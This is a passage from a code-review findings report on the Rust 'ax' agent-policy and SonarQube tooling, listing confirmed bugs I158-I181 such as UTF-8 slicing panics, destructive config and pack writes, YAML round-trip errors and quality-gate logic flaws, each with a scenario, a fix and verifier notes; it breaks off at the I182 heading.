- **Verifier:** vetted_download (remote.rs:231-265) resolves the host with to_socket_addrs, then returns only the URL. reqwest resolves the name again when it connects, so DNS rebinding can get past the check. private_ip (267-286) has no check for IPv4-mapped IPv6, 100.64.0.0/10 or 0.0.0.0/8: is_unspecified only covers 0.0.0.0, and V6 is_loopback only covers ::1. url::Url::host_str returns IPv6 literals with brackets, so name.parse::<IpAddr>() fails and the bracketed name goes to the resolver. That makes [::1] fail as a lookup error rather than through the private-address check, and every public IPv6 literal is rejected.

#### I158. Byte offsets from the lowercased prompt are used to slice the original prompt

`crates/ax-policy/src/capture.rs:289` · important · correctness · effort S · **CONFIRMED**

- **Problem:** extract_directive_body finds marker and prefix positions in `prompt.to_lowercase()` and then slices `prompt[pos + len..]` (lines 289, 298, 304). Lowercasing can change UTF-8 byte lengths (for example U+0130 grows from 2 to 3 bytes, the Kelvin sign shrinks from 3 to 1). The offset can then fall inside a multi-byte character, which panics, or it silently cuts the wrong text.
- **Scenario:** Prompt "İ never öğren bunu lütfen": in the lowercased copy "never " starts one byte later than in the original, so prompt[pos+6..] starts in the middle of 'ö' and panics with 'byte index is not a char boundary'. This runs for every prompt through propose_rule_from_prompt in preflight.
- **Fix:** Search case-insensitively on the original string (for example iterate char_indices and compare with eq_ignore_ascii_case, since all prefixes are ASCII), or map the offset back with prompt.get(..) and fall back when it is None.
- **Verifier:** capture.rs:285-304: positions come from prompt.to_lowercase() and are used to slice the original prompt. 'İ' (2 bytes) lowercases to 'i̇' (3 bytes), so later offsets move by +1. With 'İ never öğren...' the 'never ' prefix (DIRECTIVE_PREFIXES line 52) is found at lowercased byte 4. prompt[10..] falls inside 'ö' (bytes 9-10) and panics. This is reachable from ax_preflight (ax-mcp/src/tools.rs:1158/1164 via detect_directive and propose_rule_from_prompt), the prompt hook, the CLI and ax-web.

#### I159. title.truncate(72) panics on non-ASCII directive text

`crates/ax-policy/src/capture.rs:332` · important · correctness · effort S · **CONFIRMED**

- **Problem:** title_from_body joins the first 8 words and calls String::truncate(72) when the title is longer than 72 bytes. truncate panics when byte 72 is not a char boundary.
- **Scenario:** A directive whose first eight words are Cyrillic, Greek, CJK or contain emoji ("always пишите комментарии ...") gives a title above 72 bytes with byte 72 inside a 2-byte character. propose_rule_from_prompt panics during preflight.
- **Fix:** Truncate by characters (title.chars().take(72).collect()) or walk back to the nearest boundary with is_char_boundary.
- **Verifier:** capture.rs:331-332: when the title is longer than 72 bytes, title.truncate(72) runs with no char-boundary check, and String::truncate panics if byte 72 is not a char boundary. The text comes from user directives (for example Cyrillic, which is 2 bytes per letter), and the call path is the same one preflight uses (propose_rule_from_prompt -> format_rule_body -> title_from_body).

#### I160. Config writers replace an unparseable ax.json with a near-empty object

`crates/ax-policy/src/config.rs:284` · important · correctness · effort S · **CONFIRMED**

- **Problem:** Six writers (write_root_bool_at 284, write_policy_bool_at 298, write_policy_storage_at 415, write_project_stacks 458, write_project_ides 504, write_project_agents_dir 554) read the file with `.ok().and_then(from_str(..).ok()).unwrap_or_else(|| json!({}))`. A file that exists but fails to parse is treated as empty and then overwritten. The write is also not atomic (fs::write in place).
- **Scenario:** ax.json has a trailing comma or a comment after a manual edit, or is half-written by another process. The user runs `ax policy storage database`. The file is rewritten as {"policy":{"storage":"database"}} and members, index excludes, policy roots and stacks are lost. The same happens to ~/.ax/config.json through write_global_policy_storage.
- **Fix:** Extract one helper `update_config(path, |root| ...)` that returns an error when the file exists but does not parse, and writes through a temp file plus rename. Use it in all six places.
- **Verifier:** config.rs:284-287, 298-301, 415-418, 458-461, 504-507 and 554-557 all use read_to_string().ok().and_then(from_str().ok()).unwrap_or_else(json!({})). A file that exists but fails to parse is treated as {} and overwritten in place with fs::write, which is not atomic, so every other key is lost. write_global_policy_storage (405-411) shares write_policy_storage_at, so ~/.ax/config.json is affected the same way.

#### I161. A pre-existing AGENTS.md marks every other ax IDE file as intentionally removed

`crates/ax-policy/src/ide_seed.rs:637` · important · correctness · effort S · **CONFIRMED**

- **Problem:** prepare_ide_history sets `established` when ax.db exists or when any listed file exists. The list includes files users commonly own without ax (AGENTS.md, GEMINI.md, .github/copilot-instructions.md, .windsurfrules, .clinerules, .claude/CLAUDE.md). history::establish then records every absent item as `removed`, ide_removed returns true for them, and forgive_removed_ide turns the failed checks into ok.
- **Scenario:** A repository has a hand-written AGENTS.md and has never used ax. First seed: establish writes `removed` for .cursor/rules/ax.mdc, .claude/rules/ax.md, .continue/* and the rest. None of them is created, and verify_ide_bootstrap reports them as ok. The agent never gets the preflight bootstrap unless the user passes force.
- **Fix:** Derive `established` only from ax-owned evidence: an ax marker block inside a shared file, an ax-dedicated file (ax.mdc, .claude/rules/ax.md), or an existing history file. Do not use the bare existence of a shared instructions file.
- **Verifier:** ide_seed.rs:637-644: established is true when any listed file exists, AGENTS.md included. history.rs:101-120 then pushes 'removed' for every absent item on the first 'ide' sighting. leave_absent (history.rs:124-137) returns true for 'removed', so seed_cursor_rule and the other seeders at lines 259/299/362/392/422/516/552 skip their files. forgive_removed_ide (975-987) turns the 'missing' checks into ok. A repository with a hand-written AGENTS.md and no ax history therefore never gets the Cursor, Claude, Continue or Gemini bootstrap unless force is passed.

#### I162. Skill triggers match as substrings while rule triggers need whole words

`crates/ax-policy/src/matcher.rs:235` · important · correctness · effort S · **CONFIRMED**

- **Problem:** score_rule uses contains_phrase (word boundaries, covered by the test single_letter_trigger_needs_a_whole_word). score_skill uses prompt_lc.contains(&t). The description matching in the same function also splits the prompt on whitespace only, so words with trailing punctuation never match.
- **Scenario:** A skill has trigger "pr". The prompts "improve the prompt parser" and "express route" both select it with score 25. With the take(2) limit in select_matched_skills it can push out a skill that was really meant.
- **Fix:** Use contains_phrase for skill triggers as well, and strip punctuation from prompt words before the description comparison. Add the single-letter trigger test for skills.
- **Verifier:** score_rule matches triggers with contains_phrase (matcher.rs:193). score_skill uses prompt_lc.contains(&t) (around line 235), which is a raw substring test, so trigger "pr" matches "improve" and "express" and adds 25 points. The description words come from split_whitespace only, so they keep trailing punctuation. select_matched_skills keeps only the top 2 non-always skills (take(2)), so a spurious match can push out a skill that was really meant.

#### I163. Relative or not-yet-existing files are dropped before glob matching

`crates/ax-policy/src/matcher.rs:289` · important · correctness · effort S · **CONFIRMED**

- **Problem:** normalize_rel canonicalises the file path as given. A relative path is resolved against the process working directory, not against input.cwd. When canonicalize fails (file does not exist yet, or the process runs elsewhere) the raw path is kept and strip_prefix against the canonical cwd fails, so the file is silently discarded. The cwd is also canonicalised once per file.
- **Scenario:** The daemon runs with another working directory and preflight passes files ["src/App.tsx"]. No rule glob can match, so glob-scoped rules are not injected and always-apply rules with globs are never marked out of scope. The same happens for a new absolute path under /tmp/proj on macOS, where the canonical cwd is /private/tmp/proj.
- **Fix:** Join relative paths to cwd first, normalise lexically, canonicalise the nearest existing ancestor, and compute canon_cwd once outside the loop. Add a test with a relative path and a non-existent file.
- **Verifier:** MCP preflight and ax_rules pass the `files` strings through unchanged as PathBuf (tools.rs:792-797, 1950-1954). Nothing joins a relative path to input.cwd: collect_relative_files is the only use (matcher.rs:111). normalize_rel canonicalizes the path against the process working directory. When that fails, it keeps the raw path, and strip_prefix against the canonical cwd fails, so the file is dropped silently (Err(()) is ignored). The same holds for a not-yet-existing absolute path under a symlinked root such as /tmp vs /private/tmp. The cwd is canonicalized again for every file.

#### I164. Migration scan imports private, inactive, pending and template files, with a random winner for duplicates

`crates/ax-policy/src/migrate.rs:461` · important · correctness · effort M · **CONFIRMED**

- **Problem:** should_skip_entry keeps every directory whose relative path starts with ".ax/policy". That prefix also covers .ax/policy-private, .ax/policy-inactive and .ax/policy/pending. The scan also takes every .mdc and SKILL.md anywhere in the repository (templates, fixtures, docs). Duplicates are resolved by first-seen in WalkDir order, which is not sorted. classify_source hard-codes .agents/, so with a custom agentsDir the real policy files count as 'discovered' and are not removed by exclusive_to_database.
- **Scenario:** `ax policy storage database --yes` in a repository with .ax/policy/pending/rules/new.mdc (waiting for review) and .ax/policy-inactive/rules/foo.mdc next to .agents/rules/foo.mdc: the unreviewed rule becomes live in ax.db, and whether the enabled or the disabled copy of foo wins depends on directory order. In the ax repository itself every template under crates/ax-policy/templates is imported as project policy.
- **Fix:** Scan the known policy layers and the IDE folders explicitly instead of the whole tree, exclude pending, treat inactive and private as their own sources, sort entries, and resolve duplicates with the layer precedence from hierarchy.rs. Use agents_dir() in classify_source.
- **Verifier:** should_skip_entry (migrate.rs:461) returns false for every directory under `.ax/policy*`, which includes .ax/policy-private, .ax/policy-inactive and .ax/policy/pending. SKIP_DIR_NAMES does not exclude templates or fixtures, and crates/ax-policy/templates/{rules,skills,...} exists. scan_policy_candidates dedups by first seen in unsorted WalkDir order (seen_keys.insert, lines 112 and 157) and sorts only afterwards (line 186). migrate_to_database imports every candidate. classify_source hard-codes .agents/ and .ax/policy/, but agents_dir uses config::agents_dir_name, so with a custom agentsDir those files are not classed as 'ax-policy' and remove_ax_policy_file_sources skips them.

#### I165. Pack export deletes the whole --out directory before writing

`crates/ax-policy/src/pack.rs:159` · important (reported as critical) · correctness · effort S · **CONFIRMED**

- **Problem:** export_pack runs `std::fs::remove_dir_all(&pack_root)` on whatever directory the caller passes as `out`, with no check that it is an ax pack directory, and ignores the result. The CLI forwards `--out` unchanged (ax-cli commands/policy.rs:1296).
- **Scenario:** `ax policy pack export --out .` or `--out ~/Documents/team` removes the project directory or the user's folder recursively and then writes rules/, skills/ and manifest.json into the empty directory.
- **Fix:** Only clear what the export owns: remove `rules/`, `skills/` and `manifest.json` inside pack_root, and only when pack_root is empty or already holds a manifest.json with the pack schema; otherwise return an error. Report a failed cleanup instead of discarding it.
- **Verifier:** export_pack (pack.rs:153-161) sets pack_root to the caller's `out` and runs `let _ = std::fs::remove_dir_all(&pack_root)` whenever that path exists. It never checks for a manifest or any other sign that the directory is an ax pack. run_pack_export (ax-cli commands/policy.rs) turns --out into a PathBuf and passes it through unchanged. `--out .` therefore deletes the whole working directory recursively.

#### I166. Pack import decides conflicts by manifest id but writes under the frontmatter id

`crates/ax-policy/src/pack.rs:333` · important · correctness · effort S · **CONFIRMED**

- **Problem:** import_pack_with_origin looks up `local_rule_map.get(&meta.id)` (and the skill map at line 371) to decide new / identical / conflict, but apply_rule and stage_pending_rule use `doc.frontmatter.id` from the file. Nothing checks that the two are equal.
- **Scenario:** manifest.json lists rule id `new-rule` whose file has `id: english-only`. With require_review off, the None branch runs apply_rule and overwrites the local `english-only` rule without `--force` and without counting a conflict. With review on, it is staged as pending `english-only` while the summary counts a new item.
- **Fix:** After parsing, reject the item (count it under skipped or an errors list) when doc.frontmatter.id / name differs from meta.id, and verify meta.content_hash against the file when the manifest carries one.
- **Verifier:** pack.rs:322-356 builds the path from meta.id and decides through local_rule_map.get(&meta.id), but apply_rule calls store.save_rule(doc.frontmatter, ...), keyed by frontmatter.id, and stage_pending_rule writes rule_file(&dir, &doc.frontmatter.id). parse_rule_file (parse.rs:28-39) never compares the frontmatter id with the path or manifest id. With manifest id `new-rule` and frontmatter `id: english-only`, the None branch calls apply_rule and overwrites english-only without force and without counting a conflict. The skill loop (360-392) has the same issue with frontmatter.name.

#### I167. Hand-rolled YAML serialization corrupts or changes values on save

`crates/ax-policy/src/parse.rs:464` · important · correctness · effort M · **CONFIRMED**

- **Problem:** yaml_string emits a double-quoted scalar and escapes only `"`, so backslashes become YAML escapes; for values containing `:` or a newline it emits a `|` block scalar, which adds a trailing newline and breaks on leading spaces. `id`, `level`, `name`, `rootId`, `group` and `storage` are written with no quoting at all (lines 364, 394-397, 419).
- **Scenario:** A skill description `Use C:\Users paths` is written as a block scalar and comes back with a trailing `\n`; `Escape \d in regex` is written as "Escape \d in regex", which serde_yaml rejects as an unknown escape, so the saved SKILL.md no longer parses and the skill disappears at the next index. A `source: D:/shared/rules/a.mdc` gains a trailing newline on every round trip. A skill named `review: api` or a group `#perf` produces different YAML than intended.
- **Fix:** Build the frontmatter as a serde_yaml::Mapping (ordered inserts) and let serde_yaml serialize it, or at least escape `\` in the quoted form, use `|-` for block scalars and quote every free-text scalar. Add round-trip tests with backslashes, colons, `#`, leading spaces and multi-line text.
- **Verifier:** yaml_string (parse.rs:464-470) emits `|` block scalars for values that contain ':' or a newline. Clip chomping adds a trailing '\n', and get_str does not trim, so source and description values change on every round trip. For other values it emits a double-quoted scalar and escapes only '"', so `\d` becomes an invalid YAML escape and the next serde_yaml parse fails. serialize_rule and serialize_skill write id, level, name, storage, rootId and group unquoted (lines 364-365, 386-397, 412, 433-443), so `#perf` turns into a comment (null) and `review: api` fails to parse. One small nit: leading spaces inside the block scalar change the detected indentation rather than always breaking it, but the core claim holds.

#### I168. pending_diff reads the local copy from .ax/policy and ignores the item kind

`crates/ax-policy/src/review.rs:247` · important · correctness · effort S · **CONFIRMED**

- **Problem:** pending_diff looks for the active item only at `.ax/policy/rules/<id>.mdc` or `.ax/policy/skills/<id>/SKILL.md`. Project-scope items are written to `.agents/` (agents_share; stacks.rs tests assert `.agents/skills/...`), to other scope directories, or only to the database. show_pending also picks the first pending item with a matching id regardless of kind, and list_pending sorts rules first.
- **Scenario:** A pack update for the existing rule `english-only` is staged for review. `ax policy review diff english-only` and the web diff show local_body = null, so the change is presented as a brand-new rule and the reviewer cannot see what would be overwritten. For a pending skill that shares its name with a pending rule, the rule's diff is returned.
- **Fix:** Resolve the local side through PolicyStore::get_rule_doc / get_skill_doc (index row first, then the layer directories), and add a kind parameter to show_pending / pending_diff as approve_pending_kind already has.
- **Verifier:** pending_diff (review.rs:240-290) reads local items only from rules_dir(&ax_dir) / skills_dir(&ax_dir), which is .ax/policy/rules|skills (paths.rs:16-22). save_rule writes project-scope items to policy_dir_for_scope (hierarchy.rs:142: agents_dir(project_root), i.e. .agents/) or only to the database, and this repo's active english-only rule lives at .agents/rules/english-only.mdc. So local_body is None for ordinary project items. show_pending returns the first match on id alone, and items are sorted kind-first, so "rule" sorts before "skill" and the rule wins when the ids collide.

#### I169. A removed bundled skill cannot be restored by its name

`crates/ax-policy/src/seed.rs:441` · important · correctness · effort S · **CONFIRMED**

- **Problem:** restore_removed_item matches `template.rel == id || template_stem(template.rel) == id`. template_stem returns the file stem, which is `SKILL` for every `skills/<name>/SKILL.md` template, so a skill name never matches and the id `SKILL` matches all skills and returns `ambiguous`. Only the rule case is tested (restore_item_writes_one_deleted_rule_back).
- **Scenario:** The user deletes the bundled `startup` skill and later runs `ax policy restore startup` or the MCP restore action with id `startup` (ax-mcp tools.rs:724). The call fails with `no bundled rule or skill matches 'startup'`; only the undocumented full path `skills/startup/SKILL.md` works.
- **Fix:** Derive the id by kind: for `skills/<name>/SKILL.md` use `<name>`, for `rules/<id>.mdc` use `<id>` (policy_path already contains this split). When a rule and a skill share the id, accept a `rule:` / `skill:` prefix. Add a skill restore test.
- **Verifier:** seed.rs:383-385 filters on `template.rel == id || template_stem(template.rel) == id`. template_stem (441-446) returns Path::file_stem, which is "SKILL" for every skill template (rel "skills/startup/SKILL.md" etc., lines 76-84). A skill name never matches, and "SKILL" matches every skill, which hits the ambiguous error. The global fallback only checks GLOBAL_RULE_TEMPLATES, so `startup` ends in the NotFound error. Both callers (ax-mcp tools.rs:724, ax-cli policy.rs:649) pass the id unchanged.

#### I170. Stack apply records a pre-existing user file as managed, so the next upgrade overwrites it

`crates/ax-policy/src/stacks.rs:302` · important · correctness · effort S · **CONFIRMED**

- **Problem:** When a destination file exists, differs from the template and has no lock entry, apply() reports skipped_user_edit but stores the user's own content hash in the lock (`files.insert(file.rel, disk)`). On the next run `(Some(disk), Some(prev))` compares equal, user_edit is false, and the file is replaced by the template. remove() deletes it for the same reason, because its hash matches the lock.
- **Scenario:** A project already has its own .agents/skills/react-review/SKILL.md. `ax stacks apply react` reports it as a kept user edit. A later `ax stacks upgrade` (or any apply) silently overwrites the file; `ax stacks remove react` deletes it. The existing tests only cover an edit made after a first managed install.
- **Fix:** Do not write a lock hash for a file ax did not write: leave the entry absent (or store an explicit `unmanaged` marker) so the file keeps counting as a user edit, and let remove() skip entries without a managed hash. Add a test: pre-existing file, apply, upgrade, file unchanged.
- **Verifier:** In apply() (stacks.rs:293-305), a file that exists with no lock entry and differs from the template is reported as user_edit, and line 303 stores the disk hash in the lock. On the next apply the case is (Some(disk), Some(prev)) with disk == prev, so user_edit is false and line 315 overwrites the file with the template. remove() (367-372) deletes any file whose hash matches the lock entry, so it deletes the user's original file too.

#### I171. rename_rule deletes the old rule before the new one is known to save

`crates/ax-policy/src/store.rs:341` · important · correctness · effort S · **CONFIRMED**

- **Problem:** rename_rule calls delete_rule(old_id) (files and DB row) and then save_rule(new). Any failure in save_rule - validation, unknown root id, I/O error, DB error - leaves neither rule.
- **Scenario:** In the web editor or over WebDAV (ax-web dav/fs.rs:880) a rule is renamed to `Api Rules` or given an invalid storage value: the old rule file is already removed, the save returns validation_failed, and the rule content is lost (only a revision row may remain).
- **Fix:** Save the new rule first (after validating), then delete the old one; on a failed delete keep both and report it. Add a test for a rename that fails validation.
- **Verifier:** rename_rule (store.rs:300-347) checks only that the old rule exists and that the new id is free. It then calls delete_rule(old_id) and only after that calls save_rule. save_rule can still fail on an invalid storage value (early return), on a non-kebab id (after the file is written, in parse_rule_file), on resolve_item_write_dir, or on I/O or DB errors, and the old rule is already gone. It is reached from the ax-web update_rule handler (policy.rs:1123-1126) and from the WebDAV rename (dav/fs.rs:880).

#### I172. set_enabled and the storage setters resolve an id as a rule first, so a same-named skill cannot be addressed

`crates/ax-policy/src/store.rs:732` · important · correctness · effort S · **CONFIRMED**

- **Problem:** set_enabled, set_item_storage and clear_item_storage_override take one `id_or_name`, look up a rule first and return. The web handler for skills (ax-web policy.rs:152, set_skill_enabled) calls the same function. Rule ids and skill names share values in the default seed (`subagents` is both a rule and a skill in seed.rs).
- **Scenario:** In Command Center the user disables the skill `subagents`. The rule `subagents` is disabled instead, the response says ok for the skill, and the skill stays enabled.
- **Fix:** Add a kind parameter (or separate set_rule_enabled / set_skill_enabled, and the same for storage) and have each web/CLI route call the one for its kind.
- **Verifier:** set_enabled (store.rs:732-748), set_item_storage (line 606) and clear_item_storage_override (line 702) all look up get_rule_doc(id_or_name) first and return as soon as it matches. set_skill_enabled in ax-web (policy.rs:143-160) calls the same store.set_enabled(&name, ...) and answers ok with the skill name. The seed installs both rules/subagents.mdc and skills/subagents/SKILL.md (seed.rs:16, 80), and both exist in this repo, so disabling the skill `subagents` disables the rule instead.

#### I173. Legacy migration deletes or renames SonarQube projects matched only by name

`crates/ax-quality/src/bootstrap.rs:937` · important · correctness · effort M · **CONFIRMED**

- **Problem:** migrate_legacy_sonar_projects treats any project keyed `<workspace folder>-<repo>` as an old ax duplicate. If the canonical key exists it calls api/projects/delete on it, otherwise api/projects/update_key. It runs inside ensure_sonar_projects, which runs before every scan (ensure_sonar_ready_for_scan) and on auto-provision, with admin credentials and no confirmation. Nothing proves ax created the matched project.
- **Scenario:** Workspace folder `Contoso`, ship.toml project_key `ax`, repo `Web`, host pointing at a shared SonarQube. The team's real project `Contoso-Web` is renamed to `ax-Web`, or deleted with its full analysis history when `ax-Web` already exists, the first time a scan is prepared.
- **Fix:** Never delete automatically. Make the migration an explicit, logged user action (CLI flag or a Command Center button that lists the affected keys), or record the keys ax created in .ax and migrate only those.
- **Verifier:** migrate_legacy_sonar_projects (bootstrap.rs:891-965) builds legacy keys as '<folder slug>-<repo slug>' (legacy_workspace_prefixes, 181) and needs only that the key exists. If the canonical key also exists it calls delete_project, otherwise update_project_key. Nothing checks that ax created the project. ensure_sonar_projects (413-458) calls it whenever admin login succeeds, and both bootstrap (370) and the scan-preparation path (607) call ensure_sonar_projects. The damage needs a configured host where the ship.toml admin credentials are valid, such as a shared server, which limits how often it happens. The code path itself holds.

#### I174. Any HTTP 200 from /api/system/status counts as ready, and the wait loops have no request timeout

`crates/ax-quality/src/container.rs:374` · important · correctness · effort S · **CONFIRMED**

- **Problem:** wait_for_sonar, wait_for_sonar_logged (line 1023), sonar_ping_fast and bootstrap.rs sonar_reachable treat a successful status code as ready. SonarQube answers 200 with `{"status":"STARTING"}` (or DB_MIGRATION_NEEDED) before it can serve the API. The two wait loops also use `reqwest::Client::new()` with no timeout, so one stalled request outlives the 180 s deadline, which is only checked between requests.
- **Scenario:** After Install the log prints `SonarQube API is reachable` while the server is still STARTING; bootstrap_sonar then calls api/authentication/validate and reports `SonarQube login failed` or `HTTP 503`, and the user has to retry by hand.
- **Fix:** Parse the body and require `status == "UP"` for readiness (keep a separate `responding` check where only liveness matters). Build the wait client with a per-request timeout of a few seconds.
- **Verifier:** wait_for_sonar (container.rs:374-376), wait_for_sonar_logged (:1023-1024), sonar_ping_fast (:349) and bootstrap.rs sonar_reachable (:699) all count `status().is_success()` as ready and never parse the JSON `status` field. SonarQube's /api/system/status returns 200 with STARTING or DB_MIGRATION_NEEDED before it is UP. Both wait loops build `reqwest::Client::new()`, which has no request timeout, and check the deadline only between requests. So one hung request can run past the 180 s limit. After the wait, bootstrap_sonar calls validate_sonar_login (bootstrap.rs:711-726). That function returns Err("SonarQube login check failed: HTTP 503") for any status that is neither 401 nor success, which matches the reported scenario. The only part not traced in code is the external SonarQube behaviour, which is documented upstream.

#### I175. Gate lookup uses the workspace key where the scan used the repo-prefixed key

`crates/ax-quality/src/sonar.rs:591` · important · correctness · effort S · **CONFIRMED**

- **Problem:** fetch_quality_gate_inner chooses the key with `repo_names.len() <= 1`, but run_full_scan_with_log_multi builds the scan key from workspace_repo_count (line 871). emit_skipped_repos (line 789) also derives multi_repo from repo_names.len(). ax-web ship.rs calls run_full_scan_with_log_multi(..., workspace_repo_count) and then fetch_quality_gate(project_root, &repo_names) with the same single-element list.
- **Scenario:** Scan one repo 'AcmeAdvisor' from a 10-repo workspace: the analysis is stored under 'ax-AcmeAdvisor', the gate is requested for 'ax'. That returns 404 (reported as UNKNOWN, failed) or the status of an unrelated older workspace-level project.
- **Fix:** Derive scan keys and gate keys from one function that takes repo_names and workspace_repo_count, and pass workspace_repo_count into fetch_quality_gate and emit_skipped_repos.
- **Verifier:** ship.rs:998-1006 sets workspace_repo_count before retain() cuts repo_names down to the one repo that matches the chosen key. The scan gets workspace_repo_count, and build_scan_targets_with_count (sonar.rs:871) uses it to build the prefixed key. ship.rs:1043 then calls fetch_quality_gate(project_root, &repo_names) with a one-element list, and sonar.rs:591 falls back to the bare workspace_key. So the gate is read from a different project key than the one the scan wrote.

#### I176. Quality gate passes on NONE and does not wait for the analysis that was just submitted

`crates/ax-quality/src/sonar.rs:675` · important · correctness · effort M · **CONFIRMED**

- **Problem:** `passed = matches!(status, "OK" | "NONE" | "WARN")` treats 'no gate computed' as a pass. The retry loop waits only while the status is NONE; for a project that already has an older analysis the API immediately returns the previous status while the Compute Engine is still processing the new report, so the result describes the old code.
- **Scenario:** A scan uploads a report with new blocker issues. The CE task takes 40 seconds. fetch_quality_gate returns the previous OK at once and the ship gate passes. For a first scan of a large repo the 10 x 3 s retries run out, the status is still NONE, and the gate also passes.
- **Fix:** After the scan read .scannerwork/report-task.txt, poll api/ce/task?id=... until SUCCESS or FAILED (with an overall deadline), then fetch project_status by analysisId. Treat NONE as not passed (or as a separate 'pending' state) when wait_for_ce is true.
- **Verifier:** sonar.rs:664-675: the loop retries only while status == "NONE" (at most 10 x 3 s). After that, NONE counts as passed through matches!("OK"|"NONE"|"WARN"). Nothing in ax-quality waits for the CE task: there are no ce/task, ceTaskId, report-task or sonar.qualitygate.wait references. api/qualitygates/project_status therefore returns the previous analysis's status while the new report is still queued. The run_full_scan... then fetch_quality_gate sequence in ax-web ship.rs:1035-1044 follows exactly this path.

#### I177. Scanner stdout and stderr are piped but never drained while the process runs

`crates/ax-quality/src/sonar.rs:697` · important · correctness · effort S · **CONFIRMED**

- **Problem:** run_command_with_timeout sets both stdout and stderr to Stdio::piped() and then only polls try_wait. stdout is never read at all and stderr is read only after exit. Once the scanner has written more than the OS pipe buffer (16-64 KiB) it blocks in write(), try_wait never reports an exit, and after 600 seconds the scan is killed and reported as 'timed out'.
- **Scenario:** A full scan of a mid-size repo: sonar-scanner logs one or more INFO lines per sensor and per warning to stdout. As soon as that exceeds the pipe buffer the scanner hangs; every such scan takes exactly 10 minutes and fails, although the scanner itself was healthy.
- **Fix:** Send stdout to Stdio::null() (or a log file) and read stderr on a separate thread, or use wait_with_output on a helper thread with the timeout enforced from the caller. Keep only the stderr tail for the error message.
- **Verifier:** sonar.rs:697 pipes stdout and stderr. The loop at 702-730 only polls try_wait and sleeps. stdout is never read, and stderr is read only after exit. When a child fills a pipe buffer it blocks on write and never exits, so after SCAN_TIMEOUT (600s, line 13) the process is killed and reported as 'timed out'. Both run_native_scan (492) and run_container_scan (553) use this function. The container case also streams the docker/podman pull and scanner output. Whether a given scan really exceeds the buffer depends on its log volume, but sonar-scanner INFO output on real repos commonly does.

#### I178. Incremental multi-repo scans strip the repo prefix from inclusions while the base directory stays the workspace

`crates/ax-quality/src/sonar.rs:862` · important · correctness · effort S · **PLAUSIBLE**

- **Problem:** build_scan_targets_with_count strips `{repo}/` from every changed file and sets sonar.sources to the repo, but the scanner is started with current_dir(project_root) and no sonar.projectBaseDir. Sonar inclusion patterns are matched against paths relative to the project base directory, so `src/Foo.cs` does not match `Contoso-Web/src/Foo.cs`. The unit test only asserts `inclusions.contains("Foo.cs")`, which cannot detect this. (Derived from reading the code and Sonar's documented pattern semantics; not run.)
- **Scenario:** Workspace with repos Contoso-Web and ContosoPortal, two changed files. Each target gets inclusions without the repo prefix, the scanner indexes zero files, exits 0, and ax logs '✓ complete' while nothing was analyzed. Only diffs above 200 files (which fall back to **/*) are really scanned.
- **Fix:** Either keep the repo-prefixed paths in inclusions, or run each target with -Dsonar.projectBaseDir=<repo> and sources='.'. Add a test that asserts the exact inclusions string for a multi-repo target.
- **Verifier:** The mechanism is in the code. build_scan_targets_with_count strips the '{repo}/' prefix (line 862) and sets sources=repo (886). run_native_scan sets current_dir(project_root) (473) without sonar.projectBaseDir. The container scan mounts the workspace root as the working directory (/usr/src). Inclusions like 'src/Foo.cs' are therefore evaluated against a base directory where the relative path is 'Contoso-Web/src/Foo.cs'. Whether Sonar matches them depends on its relative-path pattern semantics (no automatic '**/' prefix). I could not confirm that without running the scanner, so the '0 files indexed but reported complete' outcome is not established.

#### I179. Backtick reference scan reports code fences and non-path tokens as missing files

`crates/ax-skill-catalog/src/audit.rs:684` · important · correctness · effort M · **CONFIRMED**

- **Problem:** collect_between(body, "`", "`") pairs single backticks without understanding fenced blocks, so ``` desynchronizes the pairing and whole fenced blocks become candidates. push_ref then accepts anything without a space that contains '/' or ends in a known extension. Each hit becomes a 'warn' missing-file finding, and needs_edit treats warn as requiring an edit.
- **Scenario:** A rule body contains a fenced block with `bash` on the first line and `scripts/run.sh` inside, or inline code such as `application/json`, `owner/repo` or `and/or`. The audit records missing-file warnings and every later preflight tells the agent 'Add that file or remove the reference' for a healthy skill or rule.
- **Fix:** Strip fenced code blocks before scanning, reject candidates containing newlines, and only treat a token as a path when it has a file extension or resolves under a known root. Add tests for fences and MIME-type style tokens.
- **Verifier:** collect_between(body, "`", "`") (lines 684, 688-697) pairs single backticks. For ```bash\nscripts/run.sh\n``` the first two backticks give an empty match, and the third opens a span up to the closing fence, giving "bash\nscripts/run.sh". That text has no ' ' (a newline is not checked) and contains '/', so push_ref accepts it. Inline `application/json` or `owner/repo` is also accepted because it contains '/'. reference_findings then records a 'warn' missing-file finding, and needs_edit (line 783) treats a warn as needing an edit, so the brief is injected.

#### I180. A repository whose SKILL.md is at the root cannot be installed from git

`crates/ax-skill-catalog/src/install.rs:65` · important · correctness · effort S · **CONFIRMED**

- **Problem:** discover_skills_for requires the directory name to equal the frontmatter name. For a SKILL.md at the source root the directory is the root itself, which for git sources is the random tempfile clone directory. The mismatch branch returns an error for only=None, '*' and for an explicitly requested name.
- **Scenario:** `ax skill add owner/pdf-skill` where the repository is a single skill with SKILL.md at the top level: the install fails with 'skill name pdf must match directory /var/folders/.../.tmpAb12Cd'.
- **Fix:** When the SKILL.md is at depth 0 of the source root, accept meta.name as the skill name (copy_skill already takes the name separately from the source directory).
- **Verifier:** remote.rs:34-35 clones directly into tempfile::tempdir().path(). For a source without a subpath, only_path returns that root. discover_skills_for then finds the root SKILL.md, takes the random temp directory as `dir`, and its name does not equal meta.name. The branch at install.rs:65-75 returns the 'skill name X must match directory' error for only=None, for '*', and when the requested name equals meta.name.

#### I181. Publishing fails when the target repository already contains another skill

`crates/ax-skill-catalog/src/publish.rs:22` · important · correctness · effort S · **CONFIRMED**

- **Problem:** After copying, stage_one_skill re-discovers everything under dest/skills and returns 'publish staged more than one skill' unless exactly one skill is found. Both callers pass a clone of the publish repository (or a well-known output directory), which keeps previously published skills under skills/. The test only uses an empty destination.
- **Scenario:** Publish 'pdf' to a team repository: works. Publish 'review' to the same repository: the clone contains skills/pdf, staged.len() is 2, publish fails. For the well-known directory target the new skill has already been copied in when the error is returned.
- **Fix:** Verify only the staged skill: check that dest/skills/<name>/SKILL.md parses and its name equals <name>, instead of counting all skills in the destination. Add a test with a pre-existing skill.
- **Verifier:** publish.rs:21-24 runs discover_skills over all of dest/skills after copying and fails unless exactly one skill is found. skill_catalog.rs:452-478 passes either a fresh `git_clone` of the publish remote (temp.path()) or a well-known/local output directory. Both can already hold earlier skills under skills/, so publishing a second skill fails. In the directory case the copy at line 20 has already been written when the error comes back. The test uses an empty dest only.

#### I182. security_audits slices remote HTML at a fixed byte offset

`crates/ax-skill-catalog/src/search.rs:245` · important · correctness · effort S · **CONFIRMED**

